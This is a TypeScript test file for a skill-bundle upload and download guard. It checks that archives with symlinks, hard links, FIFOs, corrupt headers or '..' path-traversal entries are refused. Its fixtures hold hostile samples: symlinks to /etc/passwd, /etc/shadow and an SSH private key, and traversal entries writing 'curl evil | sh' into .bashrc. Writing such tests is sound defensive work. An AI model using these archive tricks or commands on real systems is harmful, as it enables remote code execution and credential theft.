// SKILLY_SPEC.md §6 *Archive entry check* + *Verbatim downloads are guarded* — the web tier.
// Real archives (built in memory), read by the same libraries extraction uses. No database:
// the upload refusal returns before any query, and the proposal download takes a store seam.
//
//   node --import tsx --test src/lib/archiveEntryCheck.test.ts
import { test, beforeEach } from "node:test";
import assert from "node:assert/strict";
import { mkdtemp, mkdir, writeFile, readFile, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { create } from "tar";
import { listArchiveEntries, archiveEntryProblems, extractBundle } from "./bundle";
import { processBundleUpload } from "./uploadPipeline";
import { proposalArtifactResponse } from "./proposalArtifact";
import { clearStoredBundleVerdicts, PROPOSAL_BUNDLE_REFUSED, storedBundleProblems } from "./storedBundleGuard";
import type { ArtifactStore } from "./objectStore";
import { skillMd, zipWith, tarGzWith, corruptHeaderBlock } from "./archiveTestKit";

const LINK = 0o120777;
const FIFO = 0o010644;
const DIR = 0o040755;
const FILE = 0o100644;

beforeEach(() => clearStoredBundleVerdicts());

/** adm-zip writes its entries sorted, so compare zip results order-independently. */
const byPath = <T extends { path: string }>(xs: T[]): T[] => [...xs].sort((a, b) => (a.path < b.path ? -1 : a.path > b.path ? 1 : 0));

/** The report's bundle: SKILL.md plus a Unix symlink entry whose "content" is its target. */
const reportedZip = () =>
  zipWith([
    { path: "SKILL.md", body: skillMd("amt-link"), host: 0 },
    { path: "references/amt-link-passwd", body: "/etc/passwd", mode: LINK },
  ]);

// ── listing: zip ─────────────────────────────────────────────────────────────────────────────

test("zip: the reported symlink entry is listed as a symlink", async () => {
  const entries = await listArchiveEntries(reportedZip());
  assert.deepEqual(byPath(entries), [
    { path: "SKILL.md", kind: "file" },
    { path: "references/amt-link-passwd", kind: "symlink" },
  ]);
});

test("zip: a link is a link whatever host byte the archive claims", async () => {
  const problems = await archiveEntryProblems(zipWith([{ path: "SKILL.md", body: skillMd("x") }, { path: "l", body: "/etc/passwd", mode: LINK, host: 0 }]));
  assert.deepEqual(problems, [{ path: "l", reason: "symbolic link" }]);
});

test("zip: FIFOs, link-typed directory entries, `..` names and links under __MACOSX/ are refused", async () => {
  const problems = await archiveEntryProblems(
    zipWith([
      { path: "SKILL.md", body: skillMd("x"), mode: FILE },
      { path: "pipe", mode: FIFO },
      { path: "refs/", mode: LINK }, // a directory entry carrying link bits
      { path: "../../.bashrc", body: "echo pwned" },
      { path: "..\\..\\evil.txt", body: "x" },
      { path: "__MACOSX/._SKILL.md", body: "/etc/passwd", mode: LINK },
    ]),
  );
  assert.deepEqual(
    byPath(problems),
    byPath([
      { path: "pipe", reason: "special file" },
      { path: "refs/", reason: "symbolic link" },
      { path: "../../.bashrc", reason: "unsafe path" },
      { path: "..\\..\\evil.txt", reason: "unsafe path" },
      { path: "__MACOSX/._SKILL.md", reason: "symbolic link" },
    ]),
  );
});

test("zip: a Windows-made zip (no type bits) and a clean Unix zip with macOS junk pass", async () => {
  assert.deepEqual(await archiveEntryProblems(zipWith([{ path: "SKILL.md", body: skillMd("x"), host: 0 }, { path: "docs/a.md", body: "a", host: 0 }])), []);
  assert.deepEqual(
    await archiveEntryProblems(
      zipWith([
        { path: "pdf/", mode: DIR },
        { path: "pdf/SKILL.md", body: skillMd("pdf"), mode: FILE },
        { path: "__MACOSX/pdf/._SKILL.md", body: "junk", mode: FILE },
        { path: "pdf/.DS_Store", body: "junk", mode: FILE },
      ]),
    ),
    [],
  );
});

// ── listing: tar.gz ──────────────────────────────────────────────────────────────────────────

test("tar: symlinks, hard links and FIFOs are listed by type; extraction never saw them", async () => {
  const tgz = tarGzWith([
    { path: "SKILL.md", body: skillMd("x") },
    { path: "references/amt-link-passwd", type: "SymbolicLink", linkpath: "/etc/passwd" },
    { path: "references/hard", type: "Link", linkpath: "SKILL.md" },
    { path: "pipe", type: "FIFO" },
    { path: "../../.bashrc", body: "curl evil | sh" },
  ]);
  assert.deepEqual(await archiveEntryProblems(tgz), [
    { path: "references/amt-link-passwd", reason: "symbolic link" },
    { path: "references/hard", reason: "hard link" },
    { path: "pipe", reason: "special file" },
    { path: "../../.bashrc", reason: "unsafe path" },
  ]);
  // The extracted list (what validation and the scanners see) holds only the regular file —
  // which is exactly why the archive itself has to be checked.
  assert.deepEqual((await extractBundle(tgz)).map((f) => f.path), ["SKILL.md"]);
});

test("tar: a header the parser rejects is reported as unreadable, not silently skipped", async () => {
  const problems = await archiveEntryProblems(tarGzWith([{ path: "SKILL.md", body: skillMd("x") }], { raw: [corruptHeaderBlock("hidden.md")] }));
  assert.equal(problems.length, 1);
  assert.equal(problems[0]!.reason, "unreadable entry");
});

test("tar: a regular file with a pax long name is a plain file", async () => {
  const dir = await mkdtemp(join(tmpdir(), "skilly-aec-"));
  try {
    const long = `${"a".repeat(60)}/${"b".repeat(60)}.md`; // > 100 chars: needs a pax/long-name record
    await mkdir(join(dir, "src", "a".repeat(60)), { recursive: true });
    await writeFile(join(dir, "src", "SKILL.md"), skillMd("x"));
    await writeFile(join(dir, "src", long), "long");
    await create({ gzip: true, file: join(dir, "b.tgz"), cwd: join(dir, "src"), portable: true }, ["SKILL.md", long]);
    const entries = await listArchiveEntries(await readFile(join(dir, "b.tgz")));
    assert.deepEqual(entries, [
      { path: "SKILL.md", kind: "file" },
      { path: long, kind: "file" },
    ]);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test("tar: a truncated archive settles (no hang)", async () => {
  const truncated = tarGzWith([{ path: "SKILL.md", body: Buffer.alloc(4096, 0x61) }], { noEnd: true }).subarray(0, 60);
  await listArchiveEntries(truncated).then(
    () => undefined,
    () => undefined,
  );
});

test("an archive that is neither gzip nor zip is not listable", async () => {
  await assert.rejects(listArchiveEntries(Buffer.from("not an archive")), /unsupported archive/);
});

// ── ingest: POST /api/uploads → processBundleUpload ─────────────────────────────────────────

const access = { isPlatformAdmin: false, namespaceRoles: new Map(), userId: "00000000-0000-4000-8000-0000000000ec" };

function recordingStore(): ArtifactStore & { puts: string[] } {
  const puts: string[] = [];
  return {
    puts,
    get: async () => Buffer.alloc(0),
    put: async (key: string) => {
      puts.push(key);
    },
    delete: async () => {},
    list: async () => [],
  } as unknown as ArtifactStore & { puts: string[] };
}

test("upload: the reported zip is refused with 422 and nothing is stored", async () => {
  const store = recordingStore();
  const res = await processBundleUpload(access, reportedZip(), "amt-link.skill", "amt-link", 10 * 1024 * 1024, { store });
  assert.equal(res.status, 422);
  assert.deepEqual(await res.json(), { error: "invalid bundle", details: ['symbolic link not allowed: "references/amt-link-passwd"'] });
  assert.deepEqual(store.puts, []);
});

test("upload: a tar.gz with a symlink (silently dropped until now) is refused", async () => {
  const store = recordingStore();
  const tgz = tarGzWith([
    { path: "SKILL.md", body: skillMd("amt-link") },
    { path: "references/id_rsa", type: "SymbolicLink", linkpath: "../../../.ssh/id_rsa" },
  ]);
  const res = await processBundleUpload(access, tgz, "amt-link.tar.gz", "amt-link", 10 * 1024 * 1024, { store });
  assert.equal(res.status, 422);
  assert.deepEqual(await res.json(), { error: "invalid bundle", details: ['symbolic link not allowed: "references/id_rsa"'] });
  assert.deepEqual(store.puts, []);
});

test("upload: a `..` entry (dropped as junk until now) is refused", async () => {
  const store = recordingStore();
  const zip = zipWith([{ path: "SKILL.md", body: skillMd("dots") }, { path: "../../.bashrc", body: "curl evil | sh" }]);
  const res = await processBundleUpload(access, zip, "dots.zip", "dots", 10 * 1024 * 1024, { store });
  assert.equal(res.status, 422);
  assert.deepEqual(((await res.json()) as { details: string[] }).details, ['unsafe path: "../../.bashrc"']);
  assert.deepEqual(store.puts, []);
});

// ── download guard: GET /api/proposals/:id/artifact → proposalArtifactResponse ──────────────

function mapStore(objects: Record<string, Buffer>): ArtifactStore & { gets: number } {
  const s = {
    gets: 0,
    get: async (key: string) => {
      s.gets += 1;
      const v = objects[key];
      if (!v) throw new Error(`no object ${key}`);
      return v;
    },
    put: async () => {},
    delete: async () => {},
    list: async () => [],
  };
  return s as unknown as ArtifactStore & { gets: number };
}

test("proposal download: a stored bundle with a link answers 409 and no bytes", async () => {
  const store = mapStore({ "uploads/u/legacy.bundle": reportedZip() });
  const res = await proposalArtifactResponse({ artifactObjectKey: "uploads/u/legacy.bundle", slug: "amt-link", version: "1.0.0", revisionNo: 1 }, { store });
  assert.equal(res.status, 409);
  assert.deepEqual(await res.json(), { error: PROPOSAL_BUNDLE_REFUSED });
  assert.equal(res.headers.get("content-disposition"), null);
});

test("proposal download: a stored tar.gz with a link answers 409 too", async () => {
  const tgz = tarGzWith([{ path: "SKILL.md", body: skillMd("t") }, { path: "l", type: "SymbolicLink", linkpath: "/etc/shadow" }]);
  const res = await proposalArtifactResponse({ artifactObjectKey: "uploads/u/legacy.tgz.bundle", slug: "t", version: "1.0.0", revisionNo: 2 }, { store: mapStore({ "uploads/u/legacy.tgz.bundle": tgz }) });
  assert.equal(res.status, 409);
});

test("proposal download: a clean bundle is served byte-for-byte", async () => {
  const clean = zipWith([{ path: "SKILL.md", body: skillMd("clean"), mode: FILE }, { path: "__MACOSX/._SKILL.md", body: "junk" }]);
  const res = await proposalArtifactResponse({ artifactObjectKey: "uploads/u/clean.bundle", slug: "clean", version: "1.2.0", revisionNo: 3 }, { store: mapStore({ "uploads/u/clean.bundle": clean }) });
  assert.equal(res.status, 200);
  assert.equal(res.headers.get("content-type"), "application/zip");
  assert.match(res.headers.get("content-disposition") ?? "", /clean-1\.2\.0-rev3\.zip/);
  assert.ok(Buffer.from(await res.arrayBuffer()).equals(clean));
});

test("stored-bundle verdicts are cached per artifact key; a failed listing is not", async () => {
  const bytes = reportedZip();
  const a = await storedBundleProblems("k/cached", bytes);
  const b = await storedBundleProblems("k/cached", Buffer.from("garbage — would not even list"));
  assert.equal(a, b, "same key → the first verdict, not a re-read");
  await assert.rejects(storedBundleProblems("k/bad", Buffer.from("not an archive")));
  assert.deepEqual(await storedBundleProblems("k/bad", bytes), [{ path: "references/amt-link-passwd", reason: "symbolic link" }]);
});
